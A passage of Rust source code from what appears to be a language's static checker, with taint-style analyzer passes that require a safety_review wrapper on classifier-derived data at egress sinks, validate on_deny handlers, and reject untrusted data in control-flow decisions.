            propagate_binding(name, value, derived);
            walk_safety_expr(value, derived, errors);
        }
        Statement::Each {
            variable,
            iterable,
            body,
            ..
        }
        | Statement::EachWithIndex {
            item_var: variable,
            iterable,
            body,
            ..
        } => {
            // Iterating a derived list yields derived items (the index
            // variable of EachWithIndex is a numeric position — clean).
            if expr_references_derived(iterable, derived) {
                derived.insert(variable.clone(), false);
            }
            walk_safety_expr(iterable, derived, errors);
            walk_safety_stmts(body, derived, errors);
        }
        Statement::While {
            condition, body, ..
        } => {
            walk_safety_expr(condition, derived, errors);
            walk_safety_stmts(body, derived, errors);
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_safety_expr(condition, derived, errors);
            walk_safety_stmts(then_body, derived, errors);
            for (c, b) in else_ifs {
                walk_safety_expr(c, derived, errors);
                walk_safety_stmts(b, derived, errors);
            }
            if let Some(b) = else_body {
                walk_safety_stmts(b, derived, errors);
            }
        }
        Statement::IfThen {
            condition, body, ..
        } => {
            walk_safety_expr(condition, derived, errors);
            walk_safety_stmts(body, derived, errors);
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_safety_expr(scrutinee, derived, errors);
            for arm in arms {
                walk_safety_stmts(arm.body(), derived, errors);
            }
            if let Some(b) = else_body {
                walk_safety_stmts(b, derived, errors);
            }
        }
        Statement::Return { value, .. } | Statement::ExprStmt { expr: value, .. } => {
            walk_safety_expr(value, derived, errors)
        }
        _ => {}
    }
}

#[allow(clippy::wildcard_enum_match_arm)]
// №532 tail: the Statement/Expr arms without nested calls (Break/Continue/literals) carry nothing to walk — no security decision reads them (docs/wildcard-tail-ledger.md)
/// The sink detection on the expression tree: every guarded sink call
/// whose argument carries unwrapped classify-derived data refuses.
fn walk_safety_expr(expr: &Expr, derived: &mut DerivedMap, errors: &mut Vec<SpannedError>) {
    match expr {
        Expr::FnCall { name, args, span } => {
            if SAFETY_DOUBLES_SINKS.contains(&name.as_str()) {
                for arg in args {
                    // The wrap itself (or a wrapped alias) is the carry —
                    // anything else referencing derived data refuses.
                    let clean = expr_is_safety_review_call(arg)
                        || matches!(arg, Expr::Ident { name: v, .. } if derived.get(v) == Some(&true));
                    if !clean {
                        if let Some(var) = expr_derived_root(arg, derived) {
                            errors.push(SpannedError::at(
                                format!(
                                    "[SAFETY_DOUBLES_REQUIRED] '{}' derives from \
                                     ai_vision_classify; egress via '{}' must carry the \
                                     doubles and the review status — wrap it in \
                                     safety_review(payload, doubles, note) (naryad №1038, \
                                     ADR-0232 §2.4)",
                                    var, name
                                ),
                                span.clone(),
                            ));
                            break; // one loud refusal per sink call
                        }
                    }
                }
            }
            for arg in args {
                walk_safety_expr(arg, derived, errors);
            }
        }
        Expr::FieldAccess { object, .. } | Expr::IndexAccess { object, .. } => {
            walk_safety_expr(object, derived, errors)
        }
        Expr::BinaryOp { left, right, .. } => {
            walk_safety_expr(left, derived, errors);
            walk_safety_expr(right, derived, errors);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            walk_safety_expr(condition, derived, errors);
            walk_safety_expr(then_branch, derived, errors);
            walk_safety_expr(else_branch, derived, errors);
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_safety_expr(condition, derived, errors);
            walk_safety_stmts(then_body, derived, errors);
            for (c, b) in else_ifs {
                walk_safety_expr(c, derived, errors);
                walk_safety_stmts(b, derived, errors);
            }
            if let Some(b) = else_body {
                walk_safety_stmts(b, derived, errors);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_safety_expr(scrutinee, derived, errors);
            for arm in arms {
                walk_safety_stmts(arm.body(), derived, errors);
            }
            if let Some(b) = else_body {
                walk_safety_stmts(b, derived, errors);
            }
        }
        Expr::Try { expr, .. } => walk_safety_expr(expr, derived, errors),
        Expr::List { items, .. } => {
            for i in items {
                walk_safety_expr(i, derived, errors);
            }
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                walk_safety_expr(v, derived, errors);
            }
        }
        _ => {}
    }
}

/// `true` when the expression IS the `safety_review(...)` call — the
/// invariant's carry form.
fn expr_is_safety_review_call(expr: &Expr) -> bool {
    matches!(expr, Expr::FnCall { name, .. } if name == "safety_review")
}

#[allow(clippy::wildcard_enum_match_arm)]
// №532 tail: the Statement/Expr arms without nested calls (Break/Continue/literals) carry nothing to walk — no security decision reads them (docs/wildcard-tail-ledger.md)
/// `true` when a derived reference appears anywhere in the value's tree
/// EXCEPT under a sink call (the sink's return value does not carry its
/// payload's data — the sink check fires on the args themselves).
fn expr_references_derived(expr: &Expr, derived: &DerivedMap) -> bool {
    match expr {
        Expr::Ident { name, .. } => derived.contains_key(name),
        Expr::FnCall { name, args, .. } => {
            !SAFETY_DOUBLES_SINKS.contains(&name.as_str())
                && args.iter().any(|a| expr_references_derived(a, derived))
        }
        Expr::QualifiedCall { args, .. } => {
            args.iter().any(|a| expr_references_derived(a, derived))
        }
        Expr::FieldAccess { object, .. } | Expr::IndexAccess { object, .. } => {
            expr_references_derived(object, derived)
        }
        Expr::BinaryOp { left, right, .. } => {
            expr_references_derived(left, derived) || expr_references_derived(right, derived)
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            expr_references_derived(condition, derived)
                || expr_references_derived(then_branch, derived)
                || expr_references_derived(else_branch, derived)
        }
        Expr::Try { expr, .. } => expr_references_derived(expr, derived),
        Expr::List { items, .. } => items.iter().any(|i| expr_references_derived(i, derived)),
        Expr::StructLit { fields, .. } => {
            fields.values().any(|v| expr_references_derived(v, derived))
        }
        _ => false,
    }
}

#[allow(clippy::wildcard_enum_match_arm)]
// №532 tail: the Statement/Expr arms without nested calls (Break/Continue/literals) carry nothing to walk — no security decision reads them (docs/wildcard-tail-ledger.md)
/// The first derived variable the expression reads (the refusal's
/// evidence — the message names the variable, not the whole chain).
fn expr_derived_root(expr: &Expr, derived: &DerivedMap) -> Option<String> {
    match expr {
        Expr::Ident { name, .. } => derived.get(name).map(|_| name.clone()),
        Expr::FnCall { name, args, .. } => {
            if SAFETY_DOUBLES_SINKS.contains(&name.as_str()) {
                None
            } else {
                args.iter().find_map(|a| expr_derived_root(a, derived))
            }
        }
        Expr::QualifiedCall { args, .. } => args.iter().find_map(|a| expr_derived_root(a, derived)),
        Expr::FieldAccess { object, .. } | Expr::IndexAccess { object, .. } => {
            expr_derived_root(object, derived)
        }
        Expr::BinaryOp { left, right, .. } => {
            expr_derived_root(left, derived).or_else(|| expr_derived_root(right, derived))
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => expr_derived_root(condition, derived)
            .or_else(|| expr_derived_root(then_branch, derived))
            .or_else(|| expr_derived_root(else_branch, derived)),
        Expr::Try { expr, .. } => expr_derived_root(expr, derived),
        Expr::List { items, .. } => items.iter().find_map(|i| expr_derived_root(i, derived)),
        Expr::StructLit { fields, .. } => {
            fields.values().find_map(|v| expr_derived_root(v, derived))
        }
        _ => None,
    }
}

/// The deny-event analyzer pass (№392 §1-3):
///
/// 1. Class validation — every `on_deny(...)` selector must be `*` or a
///    known sink-class word; duplicates are loud (two handlers for one
///    class is almost certainly a copy-paste mistake, and the silent
///    last-wins resolution would hide it).
/// 2. Handler scope — `deny_event()` / `deny_reason()` are the only
///    language surface of the runtime-constructed `DenyEvent`; outside an
///    `on_deny` body they are a compile error (the event cannot be
///    forged into existence — the runtime is the only constructor).
/// 3. Exhaustive matching — a `match` over `deny_reason()` inside a
///    handler is checked for completeness over the deny-reason enum
///    (`crate::deny::DENY_REASONS`); an incomplete match without an
///    `else` arm is a compile error listing every unhandled reason, and
///    a match arm naming an unknown reason is a compile error (a typo
///    can never silently match nothing).
///
/// Messages carry the `[DENY_` prefix — the run path (`run_program`)
/// blocks on it the way it blocks on distill_to errors (ADR-0117 §2-3
/// precedent).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn check_deny_events(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    // (1) class validation + duplicate detection.
    let mut seen_classes: HashMap<&str, u32> = HashMap::new();
    for decl in declarations {
        if let Declaration::OnDeny(d) = decl {
            if !crate::deny::is_valid_class(&d.class) {
                errors.push(SpannedError::at(
                    format!(
                        "[DENY_CLASS] unknown on_deny class '{}' — expected '*' or one of: {} (Naryad #392)",
                        d.class,
                        crate::deny::SINK_CLASSES.join(", ")
                    ),
                    d.span.clone(),
                ));
                continue;
            }
            if seen_classes
                .insert(d.class.as_str(), d.span.start_line)
                .is_some()
            {
                errors.push(SpannedError::at(
                    format!(
                        "[DENY_CLASS] duplicate on_deny handler for class '{}' — the last one would silently shadow this one (Naryad #392)",
                        d.class
                    ),
                    d.span.clone(),
                ));
            }
        }
    }

    // (2)+(3) walk every declaration: statements inside an on_deny body
    // run with in_handler = true, everything else with false.
    for decl in declarations {
        match decl {
            Declaration::OnDeny(d) => {
                walk_stmts_for_deny(&d.body, true, errors);
            }
            Declaration::Pattern(p) => walk_stmts_for_deny(&p.body, false, errors),
            // Learnable patterns are prompt templates — no statement body
            // to walk (the LLM call is the body).
            Declaration::Tool(t) => {
                for m in &t.methods {
                    walk_stmts_for_deny(&m.body, false, errors);
                }
            }
            Declaration::Test(t) => walk_stmts_for_deny(&t.body, false, errors),
            Declaration::Hook(h) => walk_stmts_for_deny(&h.body, false, errors),
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    walk_stmts_for_deny(&r.body, false, errors);
                }
            }
            Declaration::Flow(f) => {
                // Flow steps are declarative; pattern references resolve
                // at runtime — no deny builtins can hide in them.
                let _ = f;
            }
            _ => {}
        }
    }
}

/// Walk a statement list for the №392 deny checks (scope + exhaustive
/// matching), recursing into every nested statement body.
fn walk_stmts_for_deny(stmts: &[Statement], in_handler: bool, errors: &mut Vec<SpannedError>) {
    for stmt in stmts {
        walk_stmt_for_deny(stmt, in_handler, errors);
    }
}

fn walk_stmt_for_deny(stmt: &Statement, in_handler: bool, errors: &mut Vec<SpannedError>) {
    match stmt {
        Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
            walk_expr_for_deny(value, in_handler, errors);
        }
        Statement::Each { iterable, body, .. }
        | Statement::EachWithIndex { iterable, body, .. } => {
            walk_expr_for_deny(iterable, in_handler, errors);
            walk_stmts_for_deny(body, in_handler, errors);
        }
        Statement::While {
            condition, body, ..
        } => {
            walk_expr_for_deny(condition, in_handler, errors);
            walk_stmts_for_deny(body, in_handler, errors);
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_expr_for_deny(condition, in_handler, errors);
            walk_stmts_for_deny(then_body, in_handler, errors);
            for (cond, body) in else_ifs {
                walk_expr_for_deny(cond, in_handler, errors);
                walk_stmts_for_deny(body, in_handler, errors);
            }
            if let Some(else_body) = else_body {
                walk_stmts_for_deny(else_body, in_handler, errors);
            }
        }
        Statement::IfThen {
            condition, body, ..
        } => {
            walk_expr_for_deny(condition, in_handler, errors);
            walk_stmts_for_deny(body, in_handler, errors);
        }
        Statement::Return { value, .. } => {
            walk_expr_for_deny(value, in_handler, errors);
        }
        Statement::ExprStmt { expr, .. } => {
            walk_expr_for_deny(expr, in_handler, errors);
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_expr_for_deny(scrutinee, in_handler, errors);
            check_deny_match_exhaustiveness(scrutinee, arms, else_body.is_some(), stmt, errors);
            for arm in arms {
                walk_stmts_for_deny(arm.body(), in_handler, errors);
            }
            if let Some(else_body) = else_body {
                walk_stmts_for_deny(else_body, in_handler, errors);
            }
        }
        Statement::Memorize(m) => walk_expr_for_deny(&m.value, in_handler, errors),
        Statement::Forget(f) => walk_expr_for_deny(&f.query, in_handler, errors),
        Statement::Relate(r) => {
            walk_expr_for_deny(&r.from, in_handler, errors);
            walk_expr_for_deny(&r.to, in_handler, errors);
        }
        Statement::Break | Statement::Continue => {}
    }
}

/// (3) Exhaustive matching over the deny-reason enum: a Match whose
/// scrutinee is a bare `deny_reason()` call inside an on_deny handler.
/// An arm naming an unknown reason is a compile error; a match without
/// an `else` arm that does not cover every reason is a compile error
/// listing exactly the unhandled reasons.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_deny_match_exhaustiveness(
    scrutinee: &Expr,
    arms: &[crate::ast::MatchArm],
    has_else: bool,
    stmt: &Statement,
    errors: &mut Vec<SpannedError>,
) {
    let is_deny_reason_scrutinee = match scrutinee {
        Expr::FnCall { name, args, .. } => name == "deny_reason" && args.is_empty(),
        _ => false,
    };
    if !is_deny_reason_scrutinee {
        return;
    }
    let mut covered: Vec<String> = Vec::new();
    for arm in arms {
        if let crate::ast::MatchArm::Exact(reason, _) = arm {
            if !crate::deny::is_known_reason(reason) {
                errors.push(SpannedError::at_expr(
                    scrutinee,
                    format!(
                        "[DENY_MATCH_UNKNOWN] match over deny_reason() names '{}' — not a deny reason; known reasons: {} (Naryad #392)",
                        reason,
                        crate::deny::DENY_REASONS.join(", ")
                    ),
                ));
            }
            covered.push(reason.clone());
        }
        // starts_with / contains / compare arms on a reason word are
        // honest wildcards-in-parts: they may match unpredictably, so
        // they disable the exhaustiveness guarantee entirely unless an
        // else arm exists.
        if !matches!(arm, crate::ast::MatchArm::Exact(_, _)) {
            return;
        }
    }
    if has_else {
        return;
    }
    let uncovered = crate::deny::uncovered_reasons(&covered);
    if !uncovered.is_empty() {
        errors.push(SpannedError::at(
            format!(
                "[DENY_MATCH_EXHAUSTIVE] match over deny_reason() is not exhaustive — unhandled deny reasons: {} (add arms or an else arm) (Naryad #392)",
                uncovered.join(", ")
            ),
            stmt.span().clone(),
        ));
    }
}

/// (2) Handler scope: deny_event()/deny_reason() outside an on_deny body
/// are a compile error; inside, recursion continues (a handler may call
/// helpers? no — DenyEvent is handler-scoped, not importable, so nested
/// calls inside expressions of the handler body are fine but a pattern
/// called FROM the handler cannot read the event — the runtime gate
/// enforces the same rule loudly).
fn walk_expr_for_deny(expr: &Expr, in_handler: bool, errors: &mut Vec<SpannedError>) {
    // №958 (the audit 12.11 M-1): the AST-walk depth guard — the second
    // line under the parser pre-scan (the scanner bounds the source; this
    // bounds the WALK when a form the scanner does not model grows deep).
    let _dg_958 = crate::depth_guard::DepthGuard::enter();
    if crate::depth_guard::DepthGuard::exceeded() {
        errors.push(SpannedError::at_expr(
            expr,
            crate::depth_guard::INPUT_TOO_DEEP_MSG.to_string(),
        ));
        return;
    }
    match expr {
        Expr::FnCall { name, args, .. } => {
            if (name == "deny_event" || name == "deny_reason") && !in_handler {
                errors.push(SpannedError::at_expr(
                    expr,
                    format!(
                        "[DENY_HANDLER_SCOPE] {}() is only available inside an on_deny handler — the DenyEvent is runtime-constructed, it cannot be forged (Naryad #392)",
                        name
                    ),
                ));
            }
            for a in args {
                walk_expr_for_deny(a, in_handler, errors);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                walk_expr_for_deny(a, in_handler, errors);
            }
        }
        Expr::FieldAccess { object, .. } => {
            walk_expr_for_deny(object, in_handler, errors);
        }
        Expr::BinaryOp { left, right, .. } => {
            walk_expr_for_deny(left, in_handler, errors);
            walk_expr_for_deny(right, in_handler, errors);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            walk_expr_for_deny(condition, in_handler, errors);
            walk_expr_for_deny(then_branch, in_handler, errors);
            walk_expr_for_deny(else_branch, in_handler, errors);
        }
        Expr::List { items, .. } => {
            for i in items {
                walk_expr_for_deny(i, in_handler, errors);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            walk_expr_for_deny(object, in_handler, errors);
            walk_expr_for_deny(index, in_handler, errors);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                walk_expr_for_deny(v, in_handler, errors);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_expr_for_deny(condition, in_handler, errors);
            walk_stmts_for_deny(then_body, in_handler, errors);
            for (cond, body) in else_ifs {
                walk_expr_for_deny(cond, in_handler, errors);
                walk_stmts_for_deny(body, in_handler, errors);
            }
            if let Some(else_body) = else_body {
                walk_stmts_for_deny(else_body, in_handler, errors);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_expr_for_deny(scrutinee, in_handler, errors);
            for arm in arms {
                walk_stmts_for_deny(arm.body(), in_handler, errors);
            }
            if let Some(else_body) = else_body {
                walk_stmts_for_deny(else_body, in_handler, errors);
            }
        }
        Expr::Try { expr: inner, .. } => {
            walk_expr_for_deny(inner, in_handler, errors);
        }
        Expr::HandleSource { .. } | Expr::ProvBind { .. } => {}
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. } => {}
    }
}

// ── Integrity: anti-injection decision gate (Наряд №327) ─────────────

/// One control-flow decision point whose deciding expression carries an
/// untrusted label (integrity axis — ADR-0154 §2.2).
#[derive(Debug, Clone)]
pub struct DecisionViolation {
    pub container: String,
    /// `"if" | "while" | "match"` — the kind of the decision point.
    pub kind: String,
    pub span: Span,
    /// The deciding expression's label.
    pub label: Label,
    /// The name of the untrusted source, when the deciding expression is
    /// a direct Source call; `<derived>` otherwise.
    pub source_name: String,
}

/// Name of the untrusted source behind a deciding expression: a direct
/// call of a №316 Source builtin names itself; everything else is
/// derived (the join poisoned the integrity — the exact origin is not
/// tracked at this precision; the boundary is documented).
fn decision_source_name(expr: &Expr, prov: &BTreeMap<String, String>) -> String {
    // Descend into the deciding expression to name the direct Source
    // call behind the untrusted label (the naryad: the message names
    // the untrusted SOURCE and the decision point). Variables bound to
    // a Source call carry their provenance through the bindings map.
    if let Expr::FnCall { name, .. } = expr {
        if matches!(
            classify(name).map(|c| c.role),
            Some(crate::builtins_classification::Role::Source)
        ) {
            return name.clone();
        }
    }
    if let Expr::Ident { name, .. } = expr {
        if let Some(origin) = prov.get(name) {
            return origin.clone();
        }
    }
    for sub in expr_operands(expr) {
        let found = decision_source_name(sub, prov);
        if found != "<derived>" {
            return found;
        }
    }
    "<derived>".to_string()
}

/// Direct sub-expressions of `expr` (one level).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn expr_operands(expr: &Expr) -> Vec<&Expr> {
    match expr {
        Expr::BinaryOp { left, right, .. } => vec![left.as_ref(), right.as_ref()],
        Expr::IfElse {
            then_branch,
            else_branch,
            ..
        } => vec![then_branch.as_ref(), else_branch.as_ref()],
        Expr::FieldAccess { object, .. } => vec![object.as_ref()],
        Expr::IndexAccess { object, index, .. } => vec![object.as_ref(), index.as_ref()],
        Expr::Try { expr, .. } => vec![expr.as_ref()],
        Expr::List { items, .. } => items.iter().collect(),
        Expr::FnCall { args, .. } | Expr::QualifiedCall { args, .. } => args.iter().collect(),
        _ => vec![],
    }
}

/// The №327 anti-injection rule: data that DECIDES control flow must be
/// `trusted`. Untrusted data as DATA is legal — the gate fires only on
/// decision positions: `if`/`else if` conditions, `while` conditions,
/// `match` scrutinees. (Sink-target decisions are the №325 classes:
/// UNTRUSTED_EXEC_DECISION / UNTRUSTED_EGRESS_NETWORK.)
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn integrity_decision_violations(declarations: &[Declaration]) -> Vec<DecisionViolation> {
    let mut violations = Vec::new();

    // Seed environment mirrors the sink-clearance pass (№322 annotations
    // on params; entity initializers via the marker lексикон; otherwise
    // bottom).
    let mut seed: BTreeMap<String, Label> = BTreeMap::new();
    for decl in declarations {
        match decl {
            Declaration::EntitySimple(e) => {
                seed.insert(e.name.clone(), entity_seed_label(Some(&e.value)));
            }
            Declaration::EntityRecord(e) => {
                let strongest = e
                    .fields
                    .iter()
                    .map(|f| entity_seed_label(Some(&f.value)))
                    .fold(Label::bottom(), |a, b| a.join(&b));
                seed.insert(e.name.clone(), strongest);
            }
            _ => {}
        }
    }

    fn check_decision(
        expr: &Expr,
        kind: &str,
        container: &str,
        env: &BTreeMap<String, Label>,
        prov: &BTreeMap<String, String>,
        violations: &mut Vec<DecisionViolation>,
    ) {
        // The try-wrapper machinery fields (ADR-0142 Struct{ok, value,
        // error}): `ok`/`error` are computed IN-TREE by the wrapper —
        // never remote content. №978's external-return label rides the
        // wrapper as a whole (the lattice is field-insensitive), so the
        // №327 gate exempts the wrapper's OWN decision fields on a
        // PROVEN try-var (`__try_var__` sentinels, set at the binding);
        // deciding on `if r.ok` after `try http_post(...)` is the
        // sanctioned try-guard form (№802's `.ok` probes). The payload
        // (`r.value`, `r.error.code` chains) keeps the untrusted label
        // and still refuses — a remote field deciding, or persisting,
        // is the B1 threat exactly as before.
        fn is_try_machinery_decision(expr: &Expr, env: &BTreeMap<String, Label>) -> bool {
            let proven = |name: &str| env.contains_key(&format!("__try_var__{name}"));
            match expr {
                Expr::Ident { name, .. } => proven(name),
                Expr::FieldAccess { object, field, .. } => {
                    matches!(field.as_str(), "ok" | "error")
                        && matches!(object.as_ref(), Expr::Ident { name, .. } if proven(name))
                }
                _ => false,
            }
        }
        if is_try_machinery_decision(expr, env) {
            return;
        }
        let label = sink_arg_label(expr, env, &BTreeMap::new());
        if label.integrity == crate::labels::Integrity::Untrusted {
            violations.push(DecisionViolation {
                container: container.to_string(),
                kind: kind.to_string(),
                span: expr.span().clone(),
                label,
                source_name: decision_source_name(expr, prov),
            });
        }
    }

    fn walk_stmts(
        stmts: &[Statement],
        container: &str,
        env: &mut BTreeMap<String, Label>,
        prov: &mut BTreeMap<String, String>,
        violations: &mut Vec<DecisionViolation>,
    ) {
        // Provenance: a variable bound to a DIRECT Source call keeps the
        // call's name; bindings derived from such a variable inherit it.
        #[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
        fn prov_of(value: &Expr, prov: &BTreeMap<String, String>) -> Option<String> {
            match value {
                Expr::FnCall { name, .. } => {
                    if matches!(
                        classify(name).map(|c| c.role),
                        Some(crate::builtins_classification::Role::Source)
                    ) {
                        return Some(name.clone());
                    }
                    // A wrapper call derives from its args' provenance.
                    for a in args_of(value) {
                        if let Some(o) = prov_of(a, prov) {
                            return Some(format!("{o} (via {name})"));
                        }
                    }
                    None
                }
                Expr::Ident { name, .. } => prov.get(name).cloned(),
                Expr::BinaryOp { left, right, .. } => {
                    prov_of(left, prov).or_else(|| prov_of(right, prov))
                }
                Expr::FieldAccess { object, .. } => {
                    if let Expr::Ident { name, .. } = object.as_ref() {
                        return prov.get(name).cloned();
                    }
                    prov_of(object, prov)
                }
                _ => None,
            }
        }
        #[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
        fn args_of(value: &Expr) -> Vec<&Expr> {
            match value {
                Expr::FnCall { args, .. } | Expr::QualifiedCall { args, .. } => {
                    args.iter().collect()
                }
                _ => vec![],
            }
        }
        for stmt in stmts {
            match stmt {
                Statement::LetBinding { name, value, .. }
                | Statement::Assign { name, value, .. } => {
                    // №327 integrity pass: origin labels are Trusted, so
                    // the empty origins map is sound here (integrity is
                    // unaffected by the conf-bearing origin labels).
                    let label = sink_arg_label(value, env, &BTreeMap::new());
                    env.insert(name.clone(), label);
                    // №978: a PROVEN try-var (the ADR-0142 wrapper) — the
                    // sentinel drives the machinery-field exemption in
                    // check_decision; the payload keeps its label.
                    if matches!(value, Expr::Try { .. }) {
                        env.insert(format!("__try_var__{name}"), Label::bottom());
                    }
                    if let Some(origin) = prov_of(value, prov) {
                        prov.insert(name.clone(), origin);
                    } else {
                        prov.remove(name);
                    }
                }
                Statement::Each {
                    variable,
                    iterable,
                    body,
                    ..
                }
                | Statement::EachWithIndex {
                    item_var: variable,
                    iterable,
                    body,
                    ..
                } => {
                    let it = sink_arg_label(iterable, env, &BTreeMap::new());
                    let mut env_body = env.clone();
                    env_body.insert(variable.clone(), it);
                    let mut prov_body = prov.clone();
                    if let Some(origin) = prov_of(iterable, prov) {
                        prov_body.insert(variable.clone(), origin);
                    }
                    walk_stmts(body, container, &mut env_body, &mut prov_body, violations);
                }
                Statement::While {
                    condition, body, ..
                } => {
                    check_decision(condition, "while", container, env, prov, violations);
                    let mut env_body = env.clone();
                    let mut prov_body = prov.clone();
                    walk_stmts(body, container, &mut env_body, &mut prov_body, violations);
                    for (k, v) in env_body {
                        let m = env.get(&k).cloned().unwrap_or_else(Label::bottom).join(&v);
                        env.insert(k, m);
                    }
                }
                Statement::IfElseBlock {
                    condition,
                    then_body,
                    else_ifs,
                    else_body,
                    ..
                } => {
                    check_decision(condition, "if", container, env, prov, violations);
                    let mut env_then = env.clone();
                    let mut prov_then = prov.clone();
                    walk_stmts(
                        then_body,
                        container,
                        &mut env_then,
                        &mut prov_then,
                        violations,
                    );
                    let mut merged = env_then;
                    for (cond, b) in else_ifs {
                        check_decision(cond, "if", container, env, prov, violations);
                        let mut env_b = env.clone();
                        let mut prov_b = prov.clone();
                        walk_stmts(b, container, &mut env_b, &mut prov_b, violations);
                        for (k, v) in env_b {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    if let Some(eb) = else_body {
                        let mut env_e = env.clone();
                        let mut prov_e = prov.clone();
                        walk_stmts(eb, container, &mut env_e, &mut prov_e, violations);
                        for (k, v) in env_e {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    } else {
                        for (k, v) in env.clone() {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    *env = merged;
                }
                Statement::IfThen {
                    condition, body, ..
                } => {
                    check_decision(condition, "if", container, env, prov, violations);
                    let mut env_t = env.clone();
                    let mut prov_t = prov.clone();
                    walk_stmts(body, container, &mut env_t, &mut prov_t, violations);
                    for (k, v) in env_t {
                        let m = env.get(&k).cloned().unwrap_or_else(Label::bottom).join(&v);
                        env.insert(k, m);
                    }
                }
                Statement::Return { .. } | Statement::ExprStmt { .. } => {}
                Statement::Match {
                    scrutinee,
                    arms,
                    else_body,
                    ..
                } => {
                    check_decision(scrutinee, "match", container, env, prov, violations);
                    let mut merged = env.clone();
                    for arm in arms {
                        let b = match arm {
                            MatchArm::Exact(_, b)
                            | MatchArm::StartsWith(_, b)
                            | MatchArm::Contains(_, b)
                            | MatchArm::Compare(_, _, b) => b,
                        };
                        let mut env_b = env.clone();
                        let mut prov_b = prov.clone();
                        walk_stmts(b, container, &mut env_b, &mut prov_b, violations);
                        for (k, v) in env_b {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    if let Some(eb) = else_body {
                        let mut env_e = env.clone();
                        let mut prov_e = prov.clone();
                        walk_stmts(eb, container, &mut env_e, &mut prov_e, violations);
                        for (k, v) in env_e {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    } else {
                        for (k, v) in env.clone() {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    *env = merged;
                }
                Statement::Memorize(_) | Statement::Forget(_) | Statement::Relate(_) => {}
                Statement::Break | Statement::Continue => {}
            }
        }
    }

    let walk_container = |stmts: &[Statement],
                          container: &str,
                          params: &[crate::ast::Param],
                          violations: &mut Vec<DecisionViolation>| {
        let mut env = seed.clone();
        let mut prov: BTreeMap<String, String> = BTreeMap::new();
        for p in params {
            let l = match &p.label {
                Some(ann) => Label::parse(&ann.raw).unwrap_or_default(),
                None => Label::bottom(),
            };
            env.insert(p.name.clone(), l);
        }
        walk_stmts(stmts, container, &mut env, &mut prov, violations);
    };

    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                walk_container(
                    &p.body,
                    &format!("pattern {}", p.name),
                    &p.params,
                    &mut violations,
                );
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    walk_container(
                        &m.body,
                        &format!("tool {}.{}", t.name, m.name),
                        &m.params,
                        &mut violations,
                    );
                }
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    walk_container(
                        &r.body,
                        &format!("route {} {}", r.method, r.path),
                        &[],
                        &mut violations,
                    );
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
                    walk_container(body, "ws handler", &[], &mut violations);
                }
            }
            Declaration::Hook(h) => {
                walk_container(
                    &h.body,
                    &format!("hook {:?}", h.phase),
                    &[],
                    &mut violations,
                );
            }
            Declaration::Test(t) => {
                walk_container(
                    &t.body,
                    &format!("test \"{}\"", t.name),
                    &[],
                    &mut violations,
                );
            }
            _ => {}
        }
    }

    violations
}

/// №611 (P0 bugfix): the check-time DDL dry-run for schema-as-code
/// declarations. For every `schema { … }` block, each table's DDL is
/// rendered by the SSOT renderer (`ast::schema_table_ddl` — the same
/// function the interpreter apply path executes) and executed on an
/// in-memory SQLite connection. Any statement SQLite rejects becomes a
/// LOUD check error carrying the schema/table spans and the rendered
